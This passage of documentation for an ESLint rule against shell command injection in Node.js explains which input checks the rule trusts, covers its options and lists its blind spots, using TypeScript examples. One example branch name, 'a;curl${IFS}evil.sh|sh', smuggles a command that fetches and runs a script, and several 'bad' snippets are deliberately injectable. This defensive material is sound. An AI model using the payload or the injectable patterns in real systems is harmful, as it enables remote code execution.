`spawn`, `spawnSync`, `execFile` or `execFileSync`, imported or required from `child_process` in
the same file; one with that name from another module, or wrapped with `promisify`, keeps the
report. The call has no options, or an object literal written in the call with no spread, computed
key or type cast. Options held in a variable (`execFile('pwsh', args, options)`) keep the report. A
callback may follow when it is a function written in the call.

The command must not come from a variable that is written again, since a later write can put another
program in front of it. It must begin with the cmdlet (an opening `(` may come first), written as `Verb-Noun` with
the verb `Get`, `Test`, `Stop` or `Restart`, and only the first value in it is read this way. Other
parameters before it may have a plain word as their value. Other verbs keep the report, since some
of those cmdlets start another program with the text (`Start-Process git -ArgumentList '-x'`). So
does a native program, which reads a quoted `-x` as an option:

```ts bad
import { execFile } from 'node:child_process';

export function log(author: string) {
  if (!/^[A-Za-z0-9._-]+$/.test(author)) throw new Error('bad author');
  execFile('powershell', ['-Command', `git log --author '${author}'`]);
}
```

A check that runs after the call, tests another variable, uses a list the rule cannot see
(`list.includes(x)` on a parameter), or a regex that is unanchored (`/[a-z]+/`) or admits a
metacharacter keeps the report.

A check on a raw request value stops counting once other code receives the value. A query, body or
cookie value may be an array (`?name[]=a`), which the code that receives it can change after the
check ran. This covers a `const` taken as it is from `req.query`, `req.body` or `req.cookies` (also
`ctx.request.body` or `await request.json()`), then passed to a call before the command: `logger.info(x)`,
`db.find({ x })`, an imported `isSafe(x)`, or the same through a `const` object or array that holds
it. Test `typeof x === 'string'` in the check, or take `String(...)` of the value: a string cannot
change. The test has to be written on the name itself, in the condition: a loose `x == 'a'` proves
nothing, since an array can pass it. Some calls only read the value: `console.log(x)`, `fetch(x)`,
`String(x)` and `Number(x)` written with the bare global name (not `globalThis.fetch(x)` or
an imported `fetch`), literal regexes, and functions called on an import of `node:path` or on a
`const` bound to `require('path')`.
A few things are not followed, so the check still counts there: a function declaration (without
overloads) or `const` function of the same file called by its name, a value nested deeper in an
argument, one copied to another name first, and a call written inside another function or callback
(`db.$transaction(async (tx) => tx.log.create({ x }))`, `items.forEach(() => save(x))`), unless the
check or the command is directly in that same function.
Other calls count when the rule cannot tell that they only read, also a method or class of the same
file and an earlier use in `execFile`.
So does a call in a branch that leaves, unless the last statement of that branch is itself a
`return`, `throw`, `break` or `continue`.

```ts bad
import { exec } from 'node:child_process';

export function handler(req, res) {
  const dir = req.query.dir;
  // `logger.info` receives dir, which may be an array
  if (!/^[a-z]+$/.test(dir)) return res.status(400).end();
  logger.info(dir);
  exec(`ls /srv/${dir}`);
}
```

```ts good
import { exec } from 'node:child_process';

export function handler(req, res) {
  const dir = req.query.dir;
  // a string cannot change after the check
  if (typeof dir !== 'string' || !/^[a-z]+$/.test(dir)) return res.status(400).end();
  logger.info(dir);
  exec(`ls /srv/${dir}`);
}
```

### Values the operator sets

A value read from `process.env` is reported by default. In CI some variables hold text an outsider
chose: `GITHUB_HEAD_REF` is the branch name of a pull request from a fork, and a branch can be
named `` a;curl${IFS}evil.sh|sh ``.

```ts bad
exec(`git checkout ${process.env.GITHUB_HEAD_REF}`);
```

With `trustEnvironment: true`, a value read from `process.env` with a fixed key is treated as set
by whoever runs the process and left alone: directly, through `const` bindings, `String()`, string
methods with literal arguments (`.trim()`, `.replace(/\0/g, '')`), literal fallbacks (`|| ''`),
and templates or `+` of such values and literals. A computed key (`process.env[name]`) is still
reported. The rule cannot see the text such a value holds, and it may hold a separator or a
wrapper, so every value after it up to the next separator is read as a program word: with
`` `${process.env.TOOL} ${file}` `` or `` `git -C ${process.env.REPO_DIR} log ${file}` ``, `file`
needs a literal allowlist or a constant. Turn it on only where no variable carries outside input.

```ts bad options={"trustEnvironment":true}
// a computed key could name any variable
export function status(name: string) {
  exec(`git -C ${process.env[name]} status`);
}
```

```ts good options={"trustEnvironment":true}
export function status() {
  exec(`git -C ${process.env.REPO_DIR} status`);
}
```

### What the rule does not see

A helper imported from another module is a runner only when it is named in `extraCallees` (see
[Runners in another module](#runners-in-another-module)).

Arguments quoted by hand for Windows are always reported, also after a test that refuses some
characters. A list of refused characters is not a check the rule can read, `cmd.exe` expands
`%VAR%` inside double quotes, and the program often comes from a caller in another file. If you
know the call is safe, disable the rule for that line and say why:

```ts bad
import { spawn } from 'node:child_process';

export function run(cmd: string, args: string[]) {
  const win = process.platform === 'win32';
  if (win && args.some((a) => /["%\r\n]/.test(a))) return;
  spawn(cmd, win ? args.map((a) => `"${a}"`) : args, { shell: win });
}
```

A wrapper command that is not on the list above is not seen. A shell program whose args come from a
call (`spawn('sh', buildArgs())`), `env -S`, PowerShell without `-Command` (a script text given
as a plain argument, `-EncodedCommand`, `-File`), and a POSIX shell whose command is the first
value of a spread the rule cannot read are not read, and neither is a command held whole
in a binding the rule cannot read as built text (a parameter or unknown binding, as with
`exec(cmd)`, `spawn(cmd, { shell: true })`, or `sh -c`). The checks on
values are written for a POSIX shell and `cmd.exe`: a PowerShell command is read with the same
word rules, apart from the quoted cmdlet parameter above.

For a request DTO field the rule cannot see a pipe registered with `app.useGlobalPipes` that
runs after the validation and changes the value, a caller of the handler in another file, or a
build that drops the parameter type the pipe reads (no `emitDecoratorMetadata`). It also cannot
see the controller method called by a name held in a value through a library helper that takes
the object and the name as separate arguments (lodash `invoke(c, k, v)`, `get(c, k).call(c, v)`),
since no runtime key is written in the file: only the shapes listed above cancel the reading.

A checked array changed in place after the check (`parts.push(y)`, `parts[0] = y`) cancels the
check. Handing it to a function, or storing it in an array or object, after the check also cancels
it when the function gave the binding an array, object or `new` value itself (`const parts =
[x]`). A parameter that receives an array from the caller (an Express query string can produce
one) and is then handed to a helper that changes it is not tracked; check the string you
interpolate. In a sloppy-mode script, a parameter of a function that uses `arguments` is never
treated as checked, since `arguments[0] = other` changes it; ES modules and TypeScript output are
strict, where it does not. An imported binding (`import { mode } from './state'`) is never treated
as checked: the other module can reassign it after the check.

## Options

| Option | Type | Default | Meaning |
| --- | --- | --- | --- |
| `extraCallees` | `string[]` | `[]` | Extra callee names to treat as always-shell command runners (checked like `exec`). This is the option for a [runner in another module](#runners-in-another-module), matched by name. |
| `trustEnvironment` | `boolean` | `false` | Do not report values read from `process.env` with a fixed key. Their text is still unknown, so values after one, up to the next separator, are read as program words. Off by default because CI variables such as `GITHUB_HEAD_REF` hold outside input. |

```js
'noctcore-security/no-shell-interpolation': ['error', { extraCallees: ['runShell', 'sh'] }]
```

**In `recommended`:** not included. With `'error'` alone, both options keep the defaults above.

## When not to use it

Leave it off for code that only runs commands built from its own fixed values, such as build scripts
and test helpers. In a repository that has both, turn it on with a `files` pattern for the code that
handles outside values.

If a call site is safe in a way the rule cannot read (a check in another function, a list from
another module), refactor to `execFile` anyway, since it is clearer, or disable the rule for that
line.
